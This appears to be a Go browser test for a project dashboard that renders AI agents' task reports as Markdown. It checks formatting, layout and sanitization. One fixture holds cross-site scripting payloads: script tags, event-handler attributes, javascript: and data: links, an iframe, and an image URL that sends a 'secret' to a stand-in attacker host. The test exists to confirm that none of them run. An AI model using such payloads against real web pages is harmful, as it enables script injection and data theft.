package ui

// Browser gate for what a task's agent wrote, drawn as Markdown (Task 20560).
// testdata/markdown_browser.js says what it drives; markdown_test.go is about
// how a text is read, and needs no browser.

import (
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/blechschmidt/cloop/pkg/multiui"
	"github.com/blechschmidt/cloop/pkg/pm"
	"github.com/blechschmidt/cloop/pkg/state"
)

type markdownBrowserResults struct {
	Error *struct {
		Message string `json:"message"`
	} `json:"error"`
	Unfetched struct {
		Refused int    `json:"refused"`
		Drawn   int    `json:"drawn"`
		Summary string `json:"summary"`
		Banner  bool   `json:"banner"`
		Offered bool   `json:"offered"`
	} `json:"unfetched"`
	Details struct {
		Description  string   `json:"description"`
		SummaryEnd   string   `json:"summary_end"`
		SummaryMarks bool     `json:"summary_marks"`
		Note         string   `json:"note"`
		Headings     []string `json:"headings"`
		Items        int      `json:"items"`
		Cells        int      `json:"cells"`
		Code         string   `json:"code"`
		Link         string   `json:"link"`
		Fonts        struct {
			Text bool `json:"text"`
			Code bool `json:"code"`
		} `json:"fonts"`
	} `json:"details"`
	Plain struct {
		Offered bool     `json:"offered"`
		Texts   []string `json:"texts"`
		Drawn   int      `json:"drawn"`
		Pressed string   `json:"pressed"`
		Kept    bool     `json:"kept"`
		Back    int      `json:"back"`
		Stored  *string  `json:"stored"`
		Without bool     `json:"without"`
	} `json:"plain"`
	Hostile struct {
		Ran        any      `json:"ran"`
		RanLater   any      `json:"ran_later"`
		Texts      int      `json:"texts"`
		Elements   int      `json:"elements"`
		Tags       []string `json:"tags"`
		Attributes []string `json:"attributes"`
		Links      []string `json:"links"`
		Shows      string   `json:"shows"`
	} `json:"hostile"`
	Long struct {
		Drawn  bool   `json:"drawn"`
		Marked bool   `json:"marked"`
		Start  string `json:"start"`
		End    string `json:"end"`
	} `json:"long"`
	History struct {
		Closed    int    `json:"closed"`
		Unoffered bool   `json:"unoffered"`
		Offered   bool   `json:"offered"`
		Terminal  bool   `json:"terminal"`
		Still     bool   `json:"still"`
		Followed  string `json:"followed"`
		Open      bool   `json:"open"`
		Plain     string `json:"plain"`
		Closes    bool   `json:"closes"`
	} `json:"history"`
	Files struct {
		Report string `json:"report"`
		Log    string `json:"log"`
	} `json:"files"`
	Widths map[string]struct {
		Page   int  `json:"page"`
		Body   int  `json:"body"`
		Log    int  `json:"log"`
		Beyond int  `json:"beyond"`
		Table  int  `json:"table"`
		Code   int  `json:"code"`
		Header bool `json:"header"`
	} `json:"widths"`
	Glasses struct {
		Unfetched   string `json:"unfetched"`
		Description string `json:"description"`
		Links       int    `json:"links"`
		Items       int    `json:"items"`
		Size        bool   `json:"size"`
		Wide        int    `json:"wide"`
		Kept        bool   `json:"kept"`
	} `json:"glasses"`
	Outside    []string `json:"outside"`
	Exceptions []string `json:"exceptions"`
}

// markdownReport is an agent's report with what is widest in one: a table of
// many columns, a line of code, an address and a name without a space.
const markdownReport = "The retry budget is **per task** now; see `pkg/provider/retry.go`.\n\n" +
	"## What changed\n\n- **Backoff** doubles up to 30 s\n  - with jitter\n- Reports `ErrBudgetExhausted`\n\n" +
	"### Numbers\n\n| Provider | p50 | p90 | p99 | Requests | Retries | Notes |\n|:--|--:|--:|--:|--:|--:|:--|\n" +
	"| anthropic | 1.2 s | 4.4 s | 9.8 s | 120,000 | 312 | honours `Retry-After` on every answer |\n" +
	"| openai | 0.9 s | 3.1 s | 7.1 s | 98,000 | 207 | |\n\n" +
	"```go\nfunc (b *Budget) Take() error { return fmt.Errorf(\"%w after %d attempts\", ErrBudgetExhausted, b.used) } // one long line of code\n```\n\n" +
	"The measurements are in [the report](https://example.com/reports/2026/retry-budget?from=2026-12-01&to=2026-12-28), at " +
	"https://example.com/observability/dashboards/ingest-pipeline-backpressure/panels/reconcile-latency-p99-by-shard-and-availability-zone, and in " +
	"OrchestratorTaskTimeoutMinutesDefaultForProvidersWithoutAnExplicitPerRequestDeadlineConfigured.\n\nTASK_DONE"

// markdownHostile is what a prompt somebody else wrote could have an agent say.
const markdownHostile = "<script>window.__pwned='script'</script> <img src=x onerror=\"window.__pwned='img'\">\n\n" +
	"![a chart](https://evil.example/log?q=secret) ![x](x\" onerror=\"window.__pwned='alt')\n\n" +
	"[link](javascript:window.__pwned='link') [entity](&#106;avascript:window.__pwned='entity') <javascript:window.__pwned='auto'> " +
	"[data](data:text/html,<script>window.__pwned='data'</script>) [ref][r] [ok](https://example.com/ \"t' onmouseover='window.__pwned=1\") [mail](mailto:a@example.com)\n\n" +
	"[r]: javascript:window.__pwned='ref'\n\n" +
	"| <svg onload=\"window.__pwned='cell'\"> | b |\n|---|---|\n| <iframe src=\"https://evil.example/\"></iframe> | <button data-action=\"removeTask\" data-arg=\"1\">x</button> |\n\n" +
	"```\"><img src=x onerror=window.__pwned='info'>\n<b onclick=window.__pwned='code'>\n```\n"

func TestMarkdown_DashboardInBrowser(t *testing.T) {
	chrome, node := browserTools(t)
	t.Setenv(multiui.EnvRoot, t.TempDir())

	done := time.Date(2026, 12, 28, 12, 0, 0, 0, time.UTC)
	cut := markdownReport[:strings.Index(markdownReport, "Retry-After")+5] + "..." // as the orchestrator stores a result
	description := "Give **every task** a budget:\n\n1. count the attempts\n2. stop at `retry_budget`"
	note := "Checked with `go test -race`:\nno *data races*."
	dir := setupProjectDir(t, "draw what agents write", []*pm.Task{
		{ID: 1, Title: "Retry budget", Status: pm.TaskDone, CompletedAt: &done, Description: description, Result: cut,
			ArtifactPath: ".cloop/tasks/1.md", Annotations: []pm.Annotation{{Timestamp: done, Author: "ai-reviewer", Text: note}}},
		{ID: 2, Title: "A text nobody vouched for", Status: pm.TaskFailed, CompletedAt: &done, Description: markdownHostile, Result: markdownHostile,
			FailureDiagnosis: markdownHostile, ArtifactPath: ".cloop/tasks/2.md"},
		{ID: 3, Title: "A long log", Status: pm.TaskDone, CompletedAt: &done, Result: "ok", ArtifactPath: ".cloop/tasks/3.md"},
		{ID: 4, Title: "Nothing written yet", Status: pm.TaskPending},
	})
	long := strings.Repeat("a line of the log, **as it is**\n", 10_000) + "**the end of the log**\n"
	for name, body := range map[string]string{"1.md": markdownReport, "2.md": markdownHostile, "3.md": long} {
		path := filepath.Join(dir, ".cloop", "tasks", name)
		if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(path, []byte(body), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	attachTo(t, dir, 1, "report.md", []byte("# Load test\n\nHeld **1,200 requests/s**.\n"))
	attachTo(t, dir, 1, "bench.log", []byte("BenchmarkParse 1000 **1234** ns/op\n"))
	journal := newJournalFixture(t, dir)
	journal.addStep(markdownReport)
	journal.addStep(strings.Repeat("Filler, _emphasised_.\n\n", historyValueCap/20) + "**the very end**")

	srv := New(dir, 0, "")
	srv.RPS, srv.Burst = 100000, 100000
	dashboard := srv.Handler()
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path != "/__step" {
			dashboard.ServeHTTP(w, r)
			return
		}
		body, _ := io.ReadAll(r.Body)
		journal.addStep(string(body))
		ps, err := state.LoadLite(dir)
		if err != nil {
			t.Error(err)
			return
		}
		srv.broadcastStateDiff(dir, ps)
		srv.pushHistory(dir)
	}))
	defer ts.Close()

	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Minute)
	defer cancel()
	raw, err := exec.CommandContext(ctx, node, mustAbs(t, "testdata/markdown_browser.js"), chrome, ts.URL).Output()
	var got markdownBrowserResults
	if jerr := json.Unmarshal(raw, &got); jerr != nil {
		t.Fatalf("driving the browser: %v / %v\n%s", err, jerr, raw)
	}
	if got.Error != nil {
		t.Fatalf("driving the browser: %s\n%s", got.Error.Message, raw)
	}
	if os.Getenv("MARKDOWN_DEBUG") != "" {
		t.Logf("%s", raw)
	}

	t.Run("without the script the text is as it was written", func(t *testing.T) {
		u := got.Unfetched
		if u.Refused == 0 || u.Drawn != 0 || u.Summary != cut || u.Banner || u.Offered {
			t.Errorf("refused %d, drawn %d, banner %v, switch %v, summary:\n%s", u.Refused, u.Drawn, u.Banner, u.Offered, u.Summary)
		}
	})
	t.Run("a task's details", func(t *testing.T) {
		d := got.Details
		if want := "<p>Give <strong>every task</strong> a budget:</p><ol><li>count the attempts</li><li>stop at <code>retry_budget</code></li></ol>"; d.Description != want {
			t.Errorf("description:\n%s\nwant:\n%s", d.Description, want)
		}
		// Cut inside a code span inside a table's cell: drawn to its end.
		if d.SummaryMarks || !strings.HasSuffix(d.SummaryEnd, "<code>Retry...</code></td></tr></tbody></table></div>") {
			t.Errorf("the summary shows its marks (%v) or lost its end: %s", d.SummaryMarks, d.SummaryEnd)
		}
		if want := "<p>Checked with <code>go test -race</code>:\nno <em>data races</em>.</p>"; d.Note != want {
			t.Errorf("annotation:\n%s\nwant:\n%s", d.Note, want)
		}
		if want := []string{"H5 What changed", "H6 Numbers"}; !slices.Equal(d.Headings, want) {
			t.Errorf("headings %q, want %q", d.Headings, want)
		}
		if d.Items != 3 || d.Cells != 14 || !strings.HasPrefix(d.Code, "func (b *Budget) Take()") {
			t.Errorf("%d items, %d cells, code %q", d.Items, d.Cells, d.Code)
		}
		to := "https://example.com/reports/2026/retry-budget?from=2026-12-01&to=2026-12-28"
		if want := to + " | _blank | noopener noreferrer | " + to; d.Link != want {
			t.Errorf("link %q, want %q", d.Link, want)
		}
		if !d.Fonts.Text || !d.Fonts.Code {
			t.Errorf("the text is in the page's type: %v, the code in a fixed one: %v", d.Fonts.Text, d.Fonts.Code)
		}
	})
	t.Run("plain text", func(t *testing.T) {
		p := got.Plain
		if want := []string{description, cut, note, markdownReport}; !slices.Equal(p.Texts, want) {
			t.Errorf("as plain text:\n%q\nwant:\n%q", p.Texts, want)
		}
		if !p.Offered || p.Drawn != 0 || p.Pressed != "true" || !p.Kept || p.Back != 4 || p.Stored != nil {
			t.Errorf("offered %v, still drawn %d, pressed %q, kept over a reload %v, drawn again %d, stored %v",
				p.Offered, p.Drawn, p.Pressed, p.Kept, p.Back, p.Stored)
		}
		if p.Without {
			t.Error("the switch is offered for a task that has nothing to switch")
		}
	})
	t.Run("a hostile text", func(t *testing.T) {
		h := got.Hostile
		if h.Ran != "" || h.RanLater != "" {
			t.Errorf("ran: %v, later %v", h.Ran, h.RanLater)
		}
		if h.Texts != 4 || h.Elements < 40 {
			t.Fatalf("%d texts of %d elements: the page did not draw what this is about", h.Texts, h.Elements)
		}
		if want := []string{"a", "code", "div", "p", "pre", "span", "table", "tbody", "td", "th", "thead", "tr"}; !slices.Equal(h.Tags, want) {
			t.Errorf("elements %v, want %v", h.Tags, want)
		}
		if want := []string{"class", "href", "rel", "target", "title"}; !slices.Equal(h.Attributes, want) {
			t.Errorf("attributes %v, want %v", h.Attributes, want)
		}
		if want := []string{"https:", "mailto:"}; !slices.Equal(h.Links, want) {
			t.Errorf("links to %v, want %v", h.Links, want)
		}
		for _, s := range []string{"<script>window.__pwned='script'</script>", "javascript:window.__pwned='link'", "🖼 a chart", `<iframe src="https://evil.example/">`} {
			if !strings.Contains(h.Shows, s) {
				t.Errorf("the page does not show %q", s)
			}
		}
	})
	t.Run("the end of a long log stays text", func(t *testing.T) {
		if l := got.Long; l.Drawn || l.Marked || l.Start != "…[truncated " || l.End != "**the end of the log**" {
			t.Errorf("%+v", l)
		}
	})
	t.Run("the event history", func(t *testing.T) {
		h := got.History
		if h.Closed != 0 || h.Unoffered {
			t.Errorf("with no step open, %d are drawn and the switch is offered: %v", h.Closed, h.Unoffered)
		}
		if !h.Offered || !h.Terminal || !h.Still {
			t.Errorf("an open step: switch offered %v, on the page's own background %v, still drawn after the list was %v", h.Offered, h.Terminal, h.Still)
		}
		if h.Followed != "true" || !h.Open {
			t.Errorf("a press on a link in an open step was the link's: %q, and left it open: %v", h.Followed, h.Open)
		}
		if h.Plain != markdownReport || !h.Closes {
			t.Errorf("closes %v, as plain text:\n%s", h.Closes, h.Plain)
		}
	})
	t.Run("attached files", func(t *testing.T) {
		if want := `<h4 class="md-h1">Load test</h4><p>Held <strong>1,200 requests/s</strong>.</p>`; got.Files.Report != want {
			t.Errorf("report.md:\n%s\nwant:\n%s", got.Files.Report, want)
		}
		if want := "pre BenchmarkParse 1000 **1234** ns/op\n"; got.Files.Log != want {
			t.Errorf("bench.log: %q, want %q", got.Files.Log, want)
		}
	})
	t.Run("nothing runs out of the page", func(t *testing.T) {
		for _, w := range []int{320, 360, 768, 1280} {
			m, ok := got.Widths[fmt.Sprint(w)]
			if !ok {
				t.Errorf("%d px was not measured", w)
				continue
			}
			if m.Page > 0 || m.Body > 0 || m.Log > 0 || m.Beyond > 0 || !m.Header {
				t.Errorf("%d px: the page overflows by %d, the dialog by %d, the output by %d, something in it reaches %d beyond, header whole %v",
					w, m.Page, m.Body, m.Log, m.Beyond, m.Header)
			}
			if w < 400 && (m.Table <= 0 || m.Code <= 0) {
				t.Errorf("%d px: the table (%d) and the code (%d) do not scroll: this fixture is not wide enough to say anything", w, m.Table, m.Code)
			}
		}
	})
	t.Run("on the glasses", func(t *testing.T) {
		g := got.Glasses
		if g.Unfetched != description {
			t.Errorf("without the script the description reads:\n%s", g.Unfetched)
		}
		if g.Description != got.Details.Description || g.Items != 3 {
			t.Errorf("%d items, description:\n%s", g.Items, g.Description)
		}
		if g.Links != 0 {
			t.Errorf("%d links, which nothing on the device can follow and its ring knows nothing of", g.Links)
		}
		if !g.Size || g.Wide != 0 {
			t.Errorf("in the page's own size: %v; wider than its column by %d px", g.Size, g.Wide)
		}
		if !g.Kept {
			t.Error("a refresh that changed nothing drew the result again, which loses the wearer's place")
		}
	})
	if len(got.Outside) > 0 {
		t.Errorf("the page asked for %v", got.Outside)
	}
	if len(got.Exceptions) > 0 {
		t.Errorf("the page threw %q", got.Exceptions)
	}
}
